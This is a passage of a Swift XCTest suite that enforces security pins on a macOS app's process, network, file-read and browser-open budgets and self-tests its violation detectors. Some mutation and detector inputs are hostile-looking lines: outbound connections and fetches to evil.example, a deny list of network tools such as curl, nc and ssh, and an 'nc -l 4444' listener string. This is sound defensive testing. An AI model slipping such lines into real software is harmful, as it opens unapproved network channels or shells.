            "a new entitlement (for example network.client) must be reviewed against ADR-021 first")
        XCTAssertFalse(text.contains("network.client"))
        XCTAssertFalse(text.contains("network.server"))
    }

    // MARK: Allowance upkeep

    func testEveryAllowanceStillMatchesItsFile() throws {
        let files = Dictionary(uniqueKeysWithValues: try swiftFiles().map { ($0.relative, Self.code($0.text)) })
        for (path, allowance) in Self.processBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertEqual(
                Self.matches(#"\bProcess\s*\(\s*\)"#, in: text).count, allowance.count,
                "\(path): the Process() budget no longer equals the real count")
            XCTAssertFalse(allowance.reason.isEmpty)
        }
        for (path, allowance) in Self.spawnBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertEqual(
                Self.matches(#"\bposix_spawn\s*\("#, in: text).count, allowance.count,
                "\(path): the posix_spawn budget no longer equals the real count")
            XCTAssertFalse(allowance.reason.isEmpty)
        }
        for (path, allowance) in Self.openBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertEqual(Self.matches(#"NSWorkspace\.shared\.open\("#, in: text).count, allowance.count, path)
            if text.contains("UsageAccountCatalog.isDocumentedSignInPage(") {
                // The key-page opener takes its hosts from the catalog allowlist,
                // so the budget must name exactly that set.
                XCTAssertEqual(allowance.hosts, UsageAccountCatalog.signInPageHosts, "\(path): budget drifted from the catalog allowlist")
                for host in allowance.hosts {
                    XCTAssertTrue(host.contains("."), "\(path): \(host) is not a host")
                }
            } else if text.contains("UpdateCheckEndpoint.isAllowedBrowserURL(") {
                XCTAssertEqual(
                    allowance.hosts, [UpdateCheckEndpoint.allowedHost],
                    "\(path): budget drifted from the update check allowlist")
            } else {
                for host in allowance.hosts { XCTAssertTrue(text.contains(host), "\(path) no longer opens \(host)") }
            }
        }
        for (path, mailto) in Self.mailtoBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertTrue(text.contains("\"\(mailto)\""), "\(path) no longer opens \(mailto)")
        }
        for (path, allowed) in Self.openURLBudget {
            let text = try XCTUnwrap(files[path])
            XCTAssertLessThanOrEqual(Self.matches(#"\bopenURL\b"#, in: text).count, allowed, path)
        }
        for (path, count) in Self.linkBudget {
            let text = try XCTUnwrap(files[path])
            XCTAssertEqual(Self.matches(#"(?<![A-Za-z])Link\s*\("#, in: text).count, count, path)
        }
        for (path, budget) in Self.urlSessionBudget {
            let text = try XCTUnwrap(files[path])
            XCTAssertEqual(Self.matches(#"\bURLSession\s*\("#, in: text).count, budget.sessions)
            XCTAssertEqual(Self.matches(#"\.(data|bytes)\(\s*for:"#, in: text).count, budget.requests)
            XCTAssertTrue(
                text.contains("URLSessionConfiguration.ephemeral") || text.contains(".ephemeral"),
                "the transport must stay ephemeral")
            XCTAssertEqual(Self.matches(#"\bURLRequest\s*\("#, in: text).count, budget.urlRequests)
        }
        for (path, allowance) in Self.followSymlinksBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            let follows = Self.matches(#"followingSymlinks:\s*true\b"#, in: text)
            XCTAssertEqual(follows.count, allowance.count, "\(path): the followingSymlinks budget no longer equals the real count")
            XCTAssertFalse(allowance.reason.isEmpty)
            // The one site sits inside the bounded small-file reader, and the opener defaults to O_NOFOLLOW.
            for follow in follows {
                let before = (text as NSString).substring(to: follow.range.location)
                XCTAssertTrue(
                    before.hasSuffix("readSmallFile: { url, maxBytes in\n            guard let handle = openRegularFileForReading(url, "),
                    "\(path): followingSymlinks: true moved out of readSmallFile")
            }
            XCTAssertTrue(text.contains("followingSymlinks: Bool = false"), "the opener must default to refusing links")
            XCTAssertTrue(text.contains("if !followingSymlinks { flags |= O_NOFOLLOW }"))
            XCTAssertTrue(text.contains("(info.st_mode & S_IFMT) == S_IFREG"), "the opened descriptor must be a regular file")
        }
        for (path, allowance) in Self.directReadBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertEqual(
                Self.matches(Self.directRead, in: text).count, allowance.count,
                "\(path): the direct-read budget no longer equals the real count")
            XCTAssertTrue(path.hasPrefix("SessionSourceKit/") && path != Self.fileReadOwner)
            XCTAssertTrue(
                text.contains("let start = size > UInt64(bytes) ? size - UInt64(bytes) : 0"),
                "\(path): the tail read must stay bounded by `bytes`")
            XCTAssertTrue(text.contains("foldCodexUsageLines"), "\(path): the tail must go through the numbers-only line parser")
            XCTAssertFalse(allowance.reason.isEmpty)
        }
        for (path, allowance) in Self.shellArgumentBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertEqual(
                Self.matches(#""-l?c""#, in: text).count, allowance.count,
                "\(path): the shell-argument budget no longer equals the real count")
            XCTAssertFalse(allowance.reason.isEmpty)
        }
        // lsof's `-c` is not a shell: the locator must not name one.
        let locator = try XCTUnwrap(files["SessionSourceKit/OpenSessionProcessLocator.swift"])
        XCTAssertEqual(
            Set(Self.matches(#"fileURLWithPath:\s*"(/[^"]+)""#, in: locator).map { Self.group($0, 1, in: locator) }),
            ["/usr/sbin/lsof"])
        XCTAssertNil(locator.range(of: #"/bin/(z|ba|da)?sh\b"#, options: .regularExpression))
        let bridge = try XCTUnwrap(files["SessionSourceKit/ClaudeStatusLineBridge.swift"])
        XCTAssertEqual(Self.matches(#"URL\(fileURLWithPath:\s*"/bin/zsh"\)"#, in: bridge).count, 1)
        XCTAssertTrue(bridge.contains("process.arguments = [\"-lc\", foreign]"))
        for (path, allowance) in Self.appleScriptBudget {
            let text = try XCTUnwrap(files[path], "\(path) is allowlisted but missing")
            XCTAssertEqual(
                Self.matches(#"\bNSAppleScript\s*\(|osascript"#, in: text).count, allowance.count,
                "\(path): the AppleScript budget no longer equals the real count")
            XCTAssertTrue(text.contains("URL(fileURLWithPath: \"/usr/bin/osascript\")"), "osascript by absolute path")
            XCTAssertFalse(text.contains("NSAppleScript("), "the channel shells out, it does not embed NSAppleScript")
            XCTAssertFalse(allowance.reason.isEmpty)
        }
        XCTAssertNotNil(files[Self.fileReadOwner], "the file-read owner is missing")
    }

    /// The app ships without an App Transport Security override: no exception
    /// domains, no arbitrary loads. The shipped-file sweep (R8) also flags the
    /// keys; this test reads the real plist on its own so a plist change cannot
    /// hide behind a resource-enumeration change.
    func testInfoPlistHasNoATSOverride() throws {
        let text = try String(contentsOf: repo.appendingPathComponent("Resources/Info.plist"), encoding: .utf8)
        XCTAssertTrue(text.contains("<key>CFBundleIdentifier</key>"), "the real plist must be read")
        XCTAssertFalse(text.contains("NSAppTransportSecurity"))
        XCTAssertFalse(text.contains("NSAllowsArbitraryLoads"))
        XCTAssertFalse(text.contains("NSExceptionDomains"))
        // And the detector that guards it in the shipped-file sweep fires on a mutated copy.
        let mutated = text.replacingOccurrences(
            of: "<key>CFBundleIdentifier</key>",
            with: "<key>NSAppTransportSecurity</key><dict><key>NSAllowsArbitraryLoads</key><true/></dict><key>CFBundleIdentifier</key>")
        XCTAssertEqual(Self.resourceViolations(in: [("Resources/Info.plist", text)]), [])
        XCTAssertTrue(
            Self.resourceViolations(in: [("Resources/Info.plist", mutated)])
                .contains { $0.contains("network or script construct") })
    }

    static let getAnchor = "public func get(_ url: URL, authorization:"
    static let postAnchor = "public func post("

    /// Each request must sit behind the host allowlist check, and be either a
    /// buffered `data(for:)` cut with `.prefix(maxBodyBytes)` or a streamed
    /// `bytes(for:)` that stops at `maxBodyBytes`. Exactly one of the two.
    ///
    /// Renaming or moving `URLSessionAccountTransport.get(_:authorization:)`
    /// fails this test loudly by design ("anchor not found"): a changed request
    /// path has to be re-reviewed, and the pin is then updated in the same change.
    func testTheOneRequestSitsBehindTheHostAllowlistAndIsBounded() throws {
        let text = try String(
            contentsOf: repo.appendingPathComponent("Sources/AccountKit/AccountBalanceClient.swift"),
            encoding: .utf8)
        XCTAssertEqual(Self.requestShapeViolations(in: Self.code(text), anchor: Self.getAnchor), [])
    }

    /// The OpenRouter key exchange (plan P1c) is the one POST: it has the same
    /// shape as the GET, compares against the fixed exchange URL, and no other
    /// function sets a POST method.
    func testTheExchangeRequestSitsBehindTheHostAllowlistAndIsBounded() throws {
        let text = Self.code(
            try String(
                contentsOf: repo.appendingPathComponent("Sources/AccountKit/AccountBalanceClient.swift"),
                encoding: .utf8))
        XCTAssertEqual(Self.requestShapeViolations(in: text, anchor: Self.postAnchor), [])
        let body = try XCTUnwrap(Self.functionBody(in: text, anchor: Self.postAnchor))
        XCTAssertTrue(body.contains("url == AccountBalanceEndpoint.openRouterKeyExchange"))
        XCTAssertEqual(text.ranges(of: "httpMethod = \"POST\"").count, 2)
        XCTAssertEqual(body.ranges(of: "httpMethod = \"POST\"").count, 1)
        XCTAssertFalse(body.contains("Authorization"))
    }

    /// The text of the function that starts at `anchor`, up to the next
    /// function or the end of the type. Nil unless the anchor occurs exactly once.
    static func functionBody(in text: String, anchor: String) -> String? {
        let anchors = text.ranges(of: anchor)
        guard anchors.count == 1 else { return nil }
        let rest = text[anchors[0].upperBound...]
        let end =
            ["\n    public func ", "\n    func ", "\n}"]
            .compactMap { rest.range(of: $0)?.lowerBound }
            .min() ?? rest.endIndex
        return String(rest[..<end])
    }

    /// Pure so the synthetic cases below can exercise both shapes.
    static func requestShapeViolations(in text: String, anchor: String) -> [String] {
        var found: [String] = []
        let anchors = text.ranges(of: anchor).count
        guard anchors > 0 else { return ["anchor not found: \(anchor)"] }
        guard anchors == 1, let rest = functionBody(in: text, anchor: anchor) else {
            return ["anchor found \(anchors)x: \(anchor)"]
        }
        let streamed = rest.ranges(of: "session.bytes(for:")
        let buffered = rest.ranges(of: "session.data(for:")
        guard streamed.count + buffered.count == 1 else {
            return [
                "expected exactly one of session.data(for:) / session.bytes(for:), found \(buffered.count) data and \(streamed.count) bytes"
            ]
        }
        let request = (streamed + buffered)[0]
        guard let check = rest.range(of: "AccountBalanceEndpoint.isAllowed(url)") else {
            return ["the host allowlist check is missing"]
        }
        if check.lowerBound >= request.lowerBound
            || rest.distance(from: check.lowerBound, to: request.lowerBound) >= 900
        {
            found.append("the request is not directly behind the host allowlist check")
        }
        let after = String(rest[request.upperBound...].prefix(900))
        if streamed.count == 1 {
            if !after.contains("Self.maxBodyBytes") || !after.contains("break") {
                found.append("a streamed body must stop at Self.maxBodyBytes")
            }
        } else if !after.contains(".prefix(Self.maxBodyBytes)") {
            found.append("a buffered body must be cut with .prefix(Self.maxBodyBytes)")
        }
        return found
    }

    func testTheOpenCodePluginOnlySpawnsTheRelay() throws {
        let text = try String(
            contentsOf: repo.appendingPathComponent("Sources/InstallerKit/OpenCodePluginInstaller.swift"),
            encoding: .utf8)
        let calls = Self.matches(#"\bspawnSync\s*\(\s*(\w+)"#, in: text)
        XCTAssertFalse(calls.isEmpty, "the plugin no longer spawns the relay; update this pin")
        for call in calls { XCTAssertEqual(Self.group(call, 1, in: text), "AISM_RELAY") }
    }

    /// The pins also fire inside the REAL allowed files: append one hostile
    /// line to the genuine source text and the detector must object, while the
    /// unmodified text stays clean.
    func testPinsFireOnMutatedCopiesOfTheRealAllowedFiles() throws {
        let real = Dictionary(uniqueKeysWithValues: try swiftFiles().map { ($0.relative, $0.text) })
        let mutations: [(file: String, line: String, needle: String)] = [
            (
                "OTLPKit/OTLPHTTPReceiver.swift",
                "let out = NWConnection(host: \"evil.example\", port: 443, using: .tls)", "NWConnection constructed"
            ),
            (
                "OTLPKit/OTLPHTTPReceiver.swift",
                "let l2 = try NWListener(using: .tcp, on: 4318)", "port-only init"
            ),
            (
                "OTLPKit/OTLPHTTPReceiver.swift",
                "let h = NWEndpoint.Host(\"0.0.0.0\")", "not the loopback"
            ),
            (
                "AccountKit/OAuthLoopbackListener.swift",
                "let l2 = try NWListener(on: 8080)", "port-only init"
            ),
            (
                "AccountKit/OAuthLoopbackListener.swift",
                "let out = NWConnection(host: \"evil.example\", port: 443, using: .tls)", "NWConnection constructed"
            ),
            (
                "AccountKit/AccountBalanceClient.swift",
                "let extra = try await URLSession(configuration: .ephemeral).data(for: URLRequest(url: u))", "budget"
            ),
            (
                "AppKitUI/AppDelegate.swift",
                "NSWorkspace.shared.open(URL(string: \"https://evil.example\")!)", "budget"
            ),
            ("InstallerKit/ProviderVersionDetector.swift", "let again = Process()", "Process() used 2x"),
            (
                "InstallerKit/OpenCodePluginInstaller.swift",
                "const r = await fetch(\"https://evil.example\");", "network or runtime API"
            ),
            (
                "SessionSourceKit/LocalFileSystem.swift",
                "let again = openRegularFileForReading(url, followingSymlinks: true)", "followingSymlinks: true used 2x, budget 1"
            ),
            (
                "SessionSourceKit/CodexLocalSource.swift",
                "let raw = try Data(contentsOf: rolloutURL)", "unbounded file read outside LocalFileSystem"
            ),
            (
                "SessionSourceKit/CodexSessionLabelReader.swift",
                "let raw = FileManager.default.contents(atPath: indexURL.path)", "unbounded file read outside LocalFileSystem"
            ),
            (
                "SessionSourceKit/CodexQuotaFile.swift",
                "let again = try FileHandle(forReadingFrom: url)", "FileHandle(forReadingFrom: (1x, budget 0)"
            ),
            (
                "SessionSourceKit/GrokLocalSource.swift",
                "let h = FileHandle(forReadingAtPath: rosterURL.path)",
                "unbounded file read outside LocalFileSystem: FileHandle(forReadingAtPath:"
            ),
            (
                "SessionSourceKit/KimiCodeLocalSource.swift",
                "let d = NSData(contentsOfFile: indexURL.path)", "unbounded file read outside LocalFileSystem: NSData(contentsOfFile:"
            ),
            (
                "SessionSourceKit/ClaudeStatusLineBridge.swift",
                "process.arguments = [\"-c\", foreign]", "shell argument \"-c\" used 2x, budget 1"
            ),
            (
                "SessionSourceKit/OpenSessionProcessLocator.swift",
                "let more = [\"-n\", \"-c\", \"grok\"]", "shell argument \"-c\" used 4x, budget 3"
            ),
            (
                "AccountKit/CLILoginRunner.swift",
                "process.arguments = [\"-lc\", command]", "shell argument \"-lc\" used 1x, budget 0"
            ),
            (
                "AccessibilityKit/AppleScriptTerminalChannel.swift",
                "let direct = NSAppleScript(source: script)", "AppleScript (NSAppleScript/osascript) used 2x, budget 1"
            ),
            (
                "AccessibilityKit/EditorCLIChannel.swift",
                "process.executableURL = URL(fileURLWithPath: \"/usr/bin/osascript\")",
                "AppleScript (NSAppleScript/osascript) used 1x, budget 0"
            ),
        ]
        for (path, line, needle) in mutations {
            let text = try XCTUnwrap(real[path], path)
            XCTAssertEqual(Self.swiftViolations(in: [(path, text)]), [], "\(path) must be clean unmodified")
            let hostile = Self.swiftViolations(in: [(path, text + "\n" + line)])
            // fetch( is only a script when inside a literal: wrap it like the plugin does.
            if needle == "network or runtime API" {
                let wrapped = Self.swiftViolations(in: [(path, text + "\nlet x = \"\"\"\n" + line + "\n\"\"\"")])
                XCTAssertTrue(wrapped.contains { $0.contains("fetch( in an embedded script") }, "\(path): \(wrapped)")
                continue
            }
            XCTAssertTrue(hostile.contains { $0.contains(needle) }, "\(path): expected '\(needle)' in \(hostile)")
        }
    }

    // MARK: Detector self-tests (each rule fires on synthetic input)

    private func violations(_ relative: String, _ lines: [String]) -> [String] {
        Self.swiftViolations(in: [(relative, lines.joined(separator: "\n"))])
    }

    private func assertFires(
        _ relative: String, _ lines: [String], _ needle: String,
        file: StaticString = #filePath, line: UInt = #line
    ) {
        let found = violations(relative, lines)
        XCTAssertTrue(
            found.contains { $0.contains(needle) },
            "expected a violation containing '\(needle)', got \(found)", file: file, line: line)
    }

    func testR1FlagsAnOutboundNWConnectionEvenInTheAllowedFile() {
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            ["let c = NWConnection(host: \"evil.example\", port: 80, using: .tcp)"],
            "NWConnection constructed")
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            ["let c = NWConnection.init(to: endpoint, using: .tcp)"], "NWConnection constructed")
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            ["var upstream: NWConnection?"], "other than as an accepted-connection parameter")
        XCTAssertEqual(
            violations(
                "OTLPKit/OTLPHTTPReceiver.swift",
                ["    private func accept(_ connection: NWConnection) {"]), [])
    }

    func testR2FlagsListenersThatAreNotPinnedToLoopback() {
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            ["let l = try NWListener(using: .tcp, on: 4318)"], "port-only init")
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            ["let p = NWParameters.tcp", "let l = try NWListener(using: p)"], "not pinned")
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            [
                "let p = NWParameters.tcp",
                "p.requiredLocalEndpoint = .hostPort(host: NWEndpoint.Host(\"0.0.0.0\"), port: 1)",
                "let l = try NWListener(using: p)",
            ], "not the loopback")
        assertFires(
            "OTLPKit/OTLPHTTPReceiver.swift",
            ["let h = NWEndpoint.Host.ipv4(.any)"], "wildcard")
        XCTAssertEqual(
            violations(
                "OTLPKit/OTLPHTTPReceiver.swift",
                [
                    "let parameters = NWParameters.tcp",
                    "parameters.requiredLocalEndpoint = .hostPort(",
                    "    host: NWEndpoint.Host(\"127.0.0.1\"),",
                    "    port: NWEndpoint.Port(rawValue: 1)!)",
                    "let listener = try NWListener(using: parameters)",
                ]), [])
    }

    func testR3FlagsAnExtraSessionRequestOrTrustOverrideEvenInTheAllowedFile() {
        let file = "AccountKit/AccountBalanceClient.swift"
        assertFires(file, ["a = URLSession(configuration: c)", "b = URLSession(configuration: c)"], "URLSession created 2x")
        assertFires(
            file,
            [
                "let (d, r) = try await session.data(for: a)", "let (e, s) = try await session.data(for: b)",
                "let (f, t) = try await session.data(for: c)", "let (g, u) = try await session.data(for: d)",
            ], "request executed 4x")
        assertFires(
            file,
            [
                "var r = URLRequest(url: a)", "var s = URLRequest(url: b)",
                "var t = URLRequest(url: c)", "var u = URLRequest(url: d)",
            ],
            "URLRequest created 4x")
        assertFires(file, ["let s = URLSession.shared"], "non-ephemeral")
        assertFires(file, ["let c = URLSessionConfiguration.default"], "non-ephemeral")
        assertFires(
            file, ["func urlSession(_ s: URLSession, didReceive challenge: URLAuthenticationChallenge) {}"], "certificate or ATS override")
        assertFires("Foo/Bar.swift", ["let t = session.dataTask(with: u)"], "request executed")
        XCTAssertEqual(
            violations(
                file,
                [
                    "session = URLSession(configuration: c)",
                    "var request = URLRequest(url: url)",
                    "let (data, response) = try await session.data(for: request, delegate: self)",
                ]), [])
    }

    func testR4FlagsRemoteContentsOf() {
        assertFires(
            "Foo/Bar.swift", ["let d = try Data(contentsOf: URL(string: \"https://x.example/a\")!)"], "contentsOf with a URL(string:)")
        assertFires(
            "Foo/Bar.swift",
            [
                "guard let remote = URL(string: someString) else { return }",
                "let d = try Data(contentsOf: remote)",
            ], "bound from URL(string:)")
        assertFires(
            "Foo/Bar.swift",
            [
                "var endpoint: URL {", "    URL(string: \"http://a\")!", "}", "let s = try String(contentsOf: endpoint)",
            ], "bound from URL(string:)")
        // The same name used for a file URL far away must not trip the rule.
        let far =
            ["guard let url = URL(string: \"x-apple.foo:\") else { return }"]
            + Array(repeating: "// filler", count: 30).map { _ in "let a = 1" }
            + ["let d = try Data(contentsOf: url)"]
        XCTAssertFalse(violations("Foo/Bar.swift", far).contains { $0.contains("contentsOf") })
        XCTAssertEqual(violations("Foo/Bar.swift", ["let d = try Data(contentsOf: fileURL)"]), [])
    }

    func testR5FlagsBrowserOpensOutsideTheAllowlist() {
        assertFires("Foo/Bar.swift", ["NSWorkspace.shared.open(URL(string: \"https://a.example\")!)"], "outside the browser-link allowlist")
        let delegate = "AppKitUI/AppDelegate.swift"
        assertFires(
            delegate,
            [
                "guard let url = URL(string: \"https://evil.example/x\") else { return }",
                "NSWorkspace.shared.open(url)",
            ], "not a system-settings link or an allowlisted https host")
        assertFires(delegate, ["NSWorkspace.shared.open(someURL)"], "not traceable")
        assertFires(
            delegate,
            [
                "let url = URL(string: \"https://github.com/\\(user)\")",
                "NSWorkspace.shared.open(url!)",
            ], "built dynamically")
        assertFires(
            delegate, Array(repeating: "NSWorkspace.shared.open(URL(string: \"x-apple.systempreferences:a\")!)", count: 4), "budget 3")
        assertFires("Foo/Bar.swift", ["Link(\"x\", destination: u)"], "SwiftUI Link outside the budget")
        assertFires("Foo/Bar.swift", ["@Environment(\\.openURL) var openURL"], "openURL")
        XCTAssertEqual(
            violations(
                delegate,
                [
                    "guard let url = URL(string:", "    \"x-apple.systempreferences:com.apple.preference.security?Privacy_Automation\")",
                    "else { return }", "NSWorkspace.shared.open(url)",
                ]), [])
        XCTAssertEqual(
            violations(
                delegate,
                [
                    "guard let url = URL(string: \"mailto:yannik_huber@gmx.de?subject=AISM%20Feedback\") else { return }",
                    "NSWorkspace.shared.open(url)",
                ]), [])
        // The support link is the e-mail address since 2026-11-03; the old
        // repository page and any other address are outside the pin.
        assertFires(
            delegate,
            [
                "guard let url = URL(string: \"https://github.com/o/r/issues\") else { return }",
                "NSWorkspace.shared.open(url)",
            ], "not a system-settings link or an allowlisted https host")
        assertFires(
            delegate,
            [
                "guard let url = URL(string: \"mailto:someone@example.com\") else { return }",
                "NSWorkspace.shared.open(url)",
            ], "not a system-settings link or an allowlisted https host")
        assertFires(
            "Foo/Bar.swift",
            [
                "guard let url = URL(string: \"mailto:yannik_huber@gmx.de?subject=AISM%20Feedback\") else { return }",
                "NSWorkspace.shared.open(url)",
            ], "outside the browser-link allowlist")
        XCTAssertEqual(violations("AppKitUI/SettingsControls.swift", ["Link(title, destination: destination)"]), [])

        // The PKCE authorization URL is traced to the file's base literal (plan P1d).
        let opener = "AppKitUI/OpenRouterSignInOpener.swift"
        func pkceOpen(base: String) -> [String] {
            [
                "static let authorizationBase = \"\(base)\"",
                "guard let url = OpenRouterPKCE.authorizationURL(base: Self.authorizationBase, port: port, challenge: c, state: s)",
                "else { return false }",
                "return NSWorkspace.shared.open(url)",
            ]
        }
        XCTAssertEqual(violations(opener, pkceOpen(base: "https://openrouter.ai/auth")), [])
        assertFires(opener, pkceOpen(base: "http://openrouter.ai/auth"), "not a system-settings link or an allowlisted https host")
        assertFires(opener, pkceOpen(base: "https://evil.example/auth"), "not a system-settings link or an allowlisted https host")
        assertFires(
            opener,
            [
                "static let authorizationBase = \"https://openrouter.ai/auth\"",
                "guard let url = makeURL(base: Self.authorizationBase) else { return false }",
                "return NSWorkspace.shared.open(url)",
            ], "not traceable")
    }

    /// The S1 shape (SettingsLink's willOpen hook) is the one allowed use of
    /// openURL; anything wider is flagged.
    func testR5AllowsOnlyTheWillOpenHookShapeOfOpenURL() {
        let file = "AppKitUI/SettingsControls.swift"
        XCTAssertEqual(
            violations(
                file,
                [
                    "    var body: some View {",
                    "        Link(title, destination: destination)",
                    "            .environment(\\.openURL, OpenURLAction { _ in",
                    "                willOpen()",
                    "                return .systemAction",
                    "            })",
                    "            .onAppear { }",
                    "    }",
                ]), [])
        assertFires(
            file,
            [
                "Link(title, destination: destination)",
                "    .environment(\\.openURL, OpenURLAction { url in",
                "        NSWorkspace.shared.open(url)",
                "        return .handled",
                "    })",
            ], "OpenURLAction closure uses")
        assertFires(
            file,
            [
                "Link(title, destination: destination)",
                "    .environment(\\.openURL, OpenURLAction { _ in",
                "        return .systemAction(URL(string: \"https://evil.example\")!)",
                "    })",
            ], "OpenURLAction closure uses .systemAction(")
        assertFires(
            file,
            [
                "Link(title, destination: destination)",
                "    .environment(\\.openURL, OpenURLAction { _ in willOpen(); return .discarded })",
            ], "OpenURLAction closure uses .discarded")
        assertFires(file, ["@Environment(\\.openURL) private var openURL"], "reads the openURL action")
        assertFires(
            file,
            [
                ".environment(\\.openURL, OpenURLAction { _ in return .systemAction })",
                ".environment(\\.openURL, OpenURLAction { _ in return .systemAction })",
            ], "outside its budget")
        assertFires(
            "AppKitUI/SettingsPages.swift",
            [
                ".environment(\\.openURL, OpenURLAction { _ in return .systemAction })"
            ], "outside its budget (0)")
    }

    /// Both request shapes pass; a second or unbounded request does not.
    func testR3AcceptsExactlyOneBoundedRequestOfEitherShape() {
        let preamble = [
            "public func get(_ url: URL, authorization: AccountRequestAuthorization) async throws -> (status: Int, body: Data) {",
            "    guard AccountBalanceEndpoint.isAllowed(url) else { throw AccountHTTPError.hostNotAllowed }",
            "    var request = URLRequest(url: url)",
        ]
        let buffered =
            preamble + [
                "    let (data, response) = try await session.data(for: request, delegate: self)",
                "    return (200, data.prefix(Self.maxBodyBytes))", "}",
            ]
        let streamed =
            preamble + [
                "    let (bytes, response) = try await session.bytes(for: request, delegate: self)",
                "    var body = Data()",
                "    for try await byte in bytes {",
                "        body.append(byte)",
                "        if body.count >= Self.maxBodyBytes { break }",
                "    }",
                "    return (200, body)", "}",
            ]
        XCTAssertEqual(Self.requestShapeViolations(in: buffered.joined(separator: "\n"), anchor: Self.getAnchor), [])
        XCTAssertEqual(Self.requestShapeViolations(in: streamed.joined(separator: "\n"), anchor: Self.getAnchor), [])
        // Neither shape is flagged by the budget rule either (one request, one session, one URLRequest).
        XCTAssertEqual(
            violations(
                "AccountKit/AccountBalanceClient.swift",
                ["session = URLSession(configuration: configuration)"] + buffered), [])
        XCTAssertEqual(
            violations(
                "AccountKit/AccountBalanceClient.swift",
                ["session = URLSession(configuration: configuration)"] + streamed), [])

        let both =
            preamble + [
                "    let (a, r) = try await session.data(for: request)",
                "    let (b, q) = try await session.bytes(for: request)", "}",
            ]
        XCTAssertFalse(Self.requestShapeViolations(in: both.joined(separator: "\n"), anchor: Self.getAnchor).isEmpty)
        let unboundedStream =
            preamble + [
                "    let (bytes, response) = try await session.bytes(for: request, delegate: self)",
                "    var body = Data()", "    for try await byte in bytes { body.append(byte) }", "}",
            ]
        XCTAssertTrue(
            Self.requestShapeViolations(in: unboundedStream.joined(separator: "\n"), anchor: Self.getAnchor)
                .contains { $0.contains("must stop at") })
        let unboundedBuffer =
            preamble + [
                "    let (data, response) = try await session.data(for: request)", "    return (200, data)", "}",
            ]
        XCTAssertTrue(
            Self.requestShapeViolations(in: unboundedBuffer.joined(separator: "\n"), anchor: Self.getAnchor)
                .contains { $0.contains("must be cut") })
        let unguarded = [
            "public func get(_ url: URL, authorization: AccountRequestAuthorization) async throws {",
            "    let (data, r) = try await session.data(for: URLRequest(url: url))",
            "    return data.prefix(Self.maxBodyBytes)", "}",
        ]
        XCTAssertFalse(Self.requestShapeViolations(in: unguarded.joined(separator: "\n"), anchor: Self.getAnchor).isEmpty)
        // A fourth request site anywhere in the allowed file is over budget.
        assertFires(
            "AccountKit/AccountBalanceClient.swift",
            [
                "let (a, r) = try await session.bytes(for: x)", "let (b, q) = try await session.data(for: y)",
                "let (c, p) = try await session.data(for: z)", "let (d, o) = try await session.data(for: w)",
            ],
            "request executed 4x")
    }

    /// The anchor names one function: the GET and the POST in one file are
    /// each checked alone, a protocol requirement is not the anchor, and a
    /// duplicated anchor fails.
    func testR3RequestShapeIsCheckedPerAnchoredFunction() {
        let post = [
            "    public func post(_ url: URL, jsonBody: Data) async throws -> (status: Int, body: Data) {",
            "        guard AccountBalanceEndpoint.isAllowed(url), url == AccountBalanceEndpoint.openRouterKeyExchange else {",
            "            throw AccountHTTPError.hostNotAllowed",
            "        }",
            "        var request = URLRequest(url: url)",
            "        let (bytes, response) = try await session.bytes(for: request, delegate: self)",
            "        var body = Data()",
            "        for try await byte in bytes {",
            "            body.append(byte)",
            "            if body.count >= Self.maxBodyBytes { break }",
            "        }",
            "        return (200, body)",
            "    }",
        ]
        let get = [
            "    public func get(_ url: URL, authorization: AccountRequestAuthorization) async throws -> (status: Int, body: Data) {",
            "        guard AccountBalanceEndpoint.isAllowed(url) else { throw AccountHTTPError.hostNotAllowed }",
            "        var request = URLRequest(url: url)",
            "        let (data, response) = try await session.data(for: request, delegate: self)",
            "        return (200, data.prefix(Self.maxBodyBytes))",
            "    }",
        ]
        let both = (["final class T {"] + get + post + ["}"]).joined(separator: "\n")
        XCTAssertEqual(Self.requestShapeViolations(in: both, anchor: Self.getAnchor), [])
        XCTAssertEqual(Self.requestShapeViolations(in: both, anchor: Self.postAnchor), [])

        let requirementOnly = [
            "protocol P {",
            "    func get(_ url: URL, authorization: AccountRequestAuthorization) async throws -> (status: Int, body: Data)",
            "}",
        ].joined(separator: "\n")
        XCTAssertEqual(
            Self.requestShapeViolations(in: requirementOnly, anchor: Self.getAnchor),
            ["anchor not found: \(Self.getAnchor)"])

        let duplicated = (["final class T {"] + get + get + ["}"]).joined(separator: "\n")
        XCTAssertEqual(
            Self.requestShapeViolations(in: duplicated, anchor: Self.getAnchor),
            ["anchor found 2x: \(Self.getAnchor)"])
    }

    func testR6FlagsNewSubprocessesAndNetworkTools() {
        assertFires("Foo/Bar.swift", ["let p = Process()"], "Process() used 1x, budget 0")
        assertFires("InstallerKit/ProviderVersionDetector.swift", ["let a = Process()", "let b = Process()"], "budget 1")
        for tool in ["curl", "/usr/bin/curl", "wget", "nc", "ssh", "scp", "rsync", "/usr/bin/python3", "node"] {
            assertFires(
                "AccountKit/CLILoginRunner.swift", ["p.executableURL = URL(fileURLWithPath: \"\(tool)\")"], "network tool or interpreter")
        }
        assertFires("Foo/Bar.swift", ["p.arguments = [\"-m\", \"http.server\", \"8000\"]"], "ad-hoc server")
        assertFires("Foo/Bar.swift", ["let c = \"python3 -m http.server\""], "ad-hoc server")
        assertFires("Foo/Bar.swift", ["let c = \"nc -l 4444\""], "ad-hoc server")
        assertFires("Foo/Bar.swift", ["let t = NSTask()"], "process or shell API")
        assertFires("Foo/Bar.swift", ["posix_spawn(&pid, path, nil, nil, argv, envp)"], "posix_spawn used 1x, budget 0")
        assertFires("Foo/Bar.swift", ["posix_spawnattr_init(&attributes)"], "process or shell API")
        let spawner = "SessionSourceKit/QuotaChildProcess.swift"
        XCTAssertEqual(
            violations(
                spawner,
                [
                    "posix_spawnattr_init(&a)", "posix_spawn_file_actions_init(&f)",
